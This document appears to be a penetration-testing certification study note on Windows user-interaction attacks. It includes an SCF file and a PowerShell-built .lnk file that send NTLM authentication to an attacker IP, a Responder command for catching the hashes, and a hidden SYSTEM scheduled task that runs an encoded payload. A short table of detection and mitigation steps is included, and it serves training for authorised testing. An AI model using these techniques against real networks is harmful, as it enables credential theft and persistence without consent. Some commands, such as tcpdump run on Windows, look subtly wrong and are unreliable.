```markdown
---
tags:
  - cpts
  - penetration-testing
  - user-interaction-attacks
date: "2023-10-15"
status: complete
difficulty: intermediate
---

# Interacting with Users

> **🎯 Objective:** Exploit human behavior and system trust relationships to capture credentials when technical privilege escalation methods are insufficient.

---

## 📋 Overview

User interaction attacks exploit the human element as the weakest link in security. These techniques target unsuspecting users through network traffic capture, malicious file placement, and credential harvesting when technical privilege escalation methods are exhausted. Focus on heavily accessed file shares and network monitoring for credential theft opportunities.

**Key Concepts:**
- Network Traffic Capture
- Process Command Line Monitoring
- Vulnerable Services Exploitation
- SCF File Hash Capture
- Malicious .lnk File Attacks

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Identify network shares and user activity:
nmap -sV -p- <target_ip>
```

### Service-Specific Enumeration
```bash
# Enumerate file shares:
smbclient -L //<target_ip> -N
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Wireshark vulnerability | Cleartext credentials captured | High |
| Docker Desktop CVE-2019-15752 | Credentials exposed via malicious executable | Medium |
| SCF file hash capture | NTLM hashes captured and cracked | High |
| Malicious .lnk files | Modern Windows versions vulnerable to credential theft | High |

### Misconfiguration Checklist
- [ ] Wireshark driver access not restricted to Administrators
- [ ] Docker Desktop version < 2.1.0.1
- [ ] SCF file placement in heavily accessed shares
- [ ] .lnk files created with malicious targets

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Wireshark Privilege Exploitation
```bash
# Check for unrestricted Npcap driver access:
icacls C:\Program Files\Wireshark\npcap\NpcapInstaller.exe /L

# Capture network traffic:
tcpdump -i <interface> -w capture.pcap
```

### Attack Vector 2: Docker Desktop CVE-2019-15752 Exploitation
```cmd
# Check for vulnerable version:
docker --version

# Verify directory permissions:
icacls C:\ProgramData\DockerDesktop\version-bin\
```

### Attack Vector 3: SCF File Hash Capture
```bash
# Create malicious @Inventory.scf file:
echo "[Shell]
Command=2
IconFile=\\10.10.14.3\share\legit.ico" > C:\@Inventory.scf

# Start Responder for NTLM capture:
sudo responder -wrf -v -I tun0
```

### Attack Vector 4: Malicious .lnk File Attacks
```powershell
# Create malicious .lnk file:
$objShell = New-Object -ComObject WScript.Shell
$lnk = $objShell.CreateShortcut("C:\@pwn.lnk")
$lnk.TargetPath = "\\<attackerIP>\@pwn.png"
$lnk.WindowStyle = 1
$lnk.IconLocation = "%windir%\system32\shell32.dll, 3"
$lnk.Description = "Browsing to the directory where this file is saved will trigger an auth request."
$lnk.HotKey = "Ctrl+Alt+O"
$lnk.Save()
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Use captured credentials for privilege escalation:
crackmapexec smb <target_ip> -u user -p password --shares
```

### Persistence & Lateral Movement
```powershell
# Create scheduled task to maintain persistence:
schtasks /create /tn "UpdateCheck" /tr "C:\Windows\System32\cmd.exe /c powershell.exe -nop -w hidden -enc <base64_encoded_payload>" /sc daily /ru SYSTEM
```

---

## 🗺️ Exam Mental Model

```text
User Interaction Attacks -> Network Traffic Capture -> Credential Harvesting
  |
  v
Process Command Line Monitoring -> Credential Exposure in Commands
  |
  v
Vulnerable Services Exploitation -> Service Version Enumeration
  |
  v
SCF File Hash Capture -> NTLM Hashes Captured and Cracked
  |
  v
Malicious .lnk File Attacks -> Modern Windows Versions Vulnerable to Credential Theft
```

> [!SUCCESS] User Interaction Rule of Thumb
> Always monitor network traffic, process command lines, and file shares for credential theft opportunities.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Wireshark vulnerability | Monitor Npcap driver access permissions | Restrict Npcap to Administrators only |
| Docker Desktop CVE-2019-15752 | Check for directory permissions and file presence | Update Docker Desktop to latest version |
| SCF file hash capture | Detect unusual .scf/.lnk file creation in shares | Implement file type restrictions on shares |
| Malicious .lnk files | Monitor SMB authentication patterns | Block SMB to external networks |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Users are often the weakest link in security chains.
> 2. Network traffic monitoring can reveal cleartext credentials.
> 3. Process command lines frequently contain embedded passwords.
> 4. SCF files trigger automatic SMB authentication (legacy systems).
> 5. Malicious .lnk files work on modern Windows versions.
> 6. File share placement strategy is critical for success.
> 7. Hash capture + offline cracking provides reliable credential theft.
> 8. Multiple attack vectors increase success probability.

---

## 🔗 Related Topics

- [[network-traffic-monitoring]]
- [[process-command-line-monitoring]]
- [[vulnerable-services-exploitation]]
- [[hash-capture-and-cracking]]

---

## 🧪 Practice

- [ ] HTB Room: user-interaction
- [ ] CTF Challenge: credential-harvesting
- [ ] Reproduce exploit manually without tools
```